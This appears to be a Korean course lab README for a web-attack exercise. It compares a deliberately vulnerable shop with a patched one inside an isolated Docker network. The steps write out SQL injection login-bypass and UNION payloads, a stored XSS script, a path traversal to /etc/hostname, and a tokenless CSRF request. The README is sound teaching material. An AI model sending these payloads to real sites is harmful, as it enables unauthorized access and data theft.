# 18강 웹 공격

18강 "따라 해 보기"의 실행 순서다. 일부러 취약하게 만든 쇼핑몰(old)에서 취약점을 확인하고, 고친 쇼핑몰(new)에 같은 요청을 보내 비교한다. 네트워크는 `internal: true`라 VM 밖에서 접속할 수 없다. **이 앱을 VM 밖에 띄우지 않고, 허가 없이 다른 사이트에 같은 입력을 보내지 않는다.**

## 필요한 것

| 항목 | 값 |
|---|---|
| 서버 | sec-1 (1강에서 준비한 실습 VM, Docker와 Compose 설치됨) |
| 이미지 | ubuntu:24.04 + Python, SQLite. 1단계에서 만든다 |
| 네트워크 | `internal: true`라 VM 밖으로 나가지 않는다 |

| 이름 | 주소 | 역할 |
|---|---|---|
| old.example.com | 172.16.10.11 | 취약한 쇼핑몰 |
| new.example.com | 172.16.10.10 | 고친 쇼핑몰 |
| client | 172.16.10.30 | 요청을 보내는 쪽 |

## 이 폴더의 파일

| 파일 | 내용 |
|---|---|
| `compose.yaml` | 컨테이너 세 개(old, new, client) |
| `box/` | 세 컨테이너가 함께 쓰는 이미지 |
| `app/shop.py` | 취약한 코드와 고친 코드가 나란히 있는 쇼핑몰 |
| `files/guide.txt` | 6단계에서 여는 안내문 |
| `web.sh` | client에서 쇼핑몰에 요청을 보낸다 |

`app/shop.py` 하나에 취약한 코드와 고친 코드가 나란히 있다. `NEW`로 갈라지는 줄을 비교한다. 로그인 쿠키(UID)는 설명을 간단하게 하려고 회원 번호를 그대로 쓴다. 실제로는 이렇게 하지 않으며, 세션 번호처럼 예측할 수 없는 값을 쓴다.

## 실행 순서

### 1단계: 두 쇼핑몰 띄우기

```bash
cd ~/info-security-labs && git pull && cd ~
cp -r info-security-labs/ch18-web-attack ~/ch18 && cd ~/ch18
docker compose up -d --build
./web.sh old /login -d "name=hana" -d "pw=spring"
./web.sh old /login -d "name=hana" -d "pw=wrong"
```

### 2단계: SQL Injection으로 로그인 우회

```bash
./web.sh old /login -d "name=hana' -- " -d "pw=wrong"
docker compose logs old | tail -1
```

### 3단계: SQL 오류와 UNION으로 회원 정보 조회

```bash
./web.sh old "/search?q=apple"
./web.sh old "/search?q=%27"
./web.sh old /search -G --data-urlencode "q=x' UNION SELECT name, address FROM members -- "
```

### 4단계: 고친 코드에 같은 입력 보내기

```bash
./web.sh new /login -d "name=hana' -- " -d "pw=wrong"
./web.sh new "/search?q=%27"
./web.sh new /search -G --data-urlencode "q=x' UNION SELECT name, address FROM members -- "
grep -c "name=? AND pw=?" app/shop.py
```

### 5단계: 저장형 XSS와 출력 인코딩

```bash
for s in old new; do ./web.sh $s /review --data-urlencode "body=<script>alert(1)</script>"; done
./web.sh old /review
./web.sh new /review
```

### 6단계: 경로 조작으로 폴더 밖의 파일 열기

```bash
./web.sh old "/file?name=guide.txt"
./web.sh old "/file?name=../etc/hostname"
./web.sh new "/file?name=../etc/hostname"
./web.sh new "/file?name=guide.txt"
```

### 7단계: CSRF 토큰 없이 주소 변경 요청

```bash
./web.sh old /login -d "name=hana" -d "pw=spring"
./web.sh new /login -d "name=hana" -d "pw=spring"
./web.sh old /address -d "to=Jeju 9"; ./web.sh old /me
./web.sh new /address -d "to=Jeju 9"; ./web.sh new /me
```

### 8단계: CSRF 토큰을 넣은 정상 요청

```bash
./web.sh new /form
T=$(./web.sh new /form)
./web.sh new /address -d "to=Daejeon 3" -d "$T"; ./web.sh new /me
```

### 9단계: 정리

```bash
docker compose down && cd ~ && rm -rf ~/ch18
```

## 자주 만나는 오류

| 증상 | 원인 | 해결 |
|---|---|---|
| `SQL error: near …` | 따옴표나 공백이 빠짐 | 명령을 그대로 복사한다 |
| `login first` | 로그인하지 않음 | 7단계의 로그인부터 한다 |
| 후기가 여러 번 보임 | 5단계를 반복함 | 정상이다. 컨테이너를 다시 시작하면 비워진다 |
| `Pool overlaps with other one` | 서브넷이 겹치는 실습 네트워크가 남아 있음 | 그 실습 폴더에서 docker compose down |
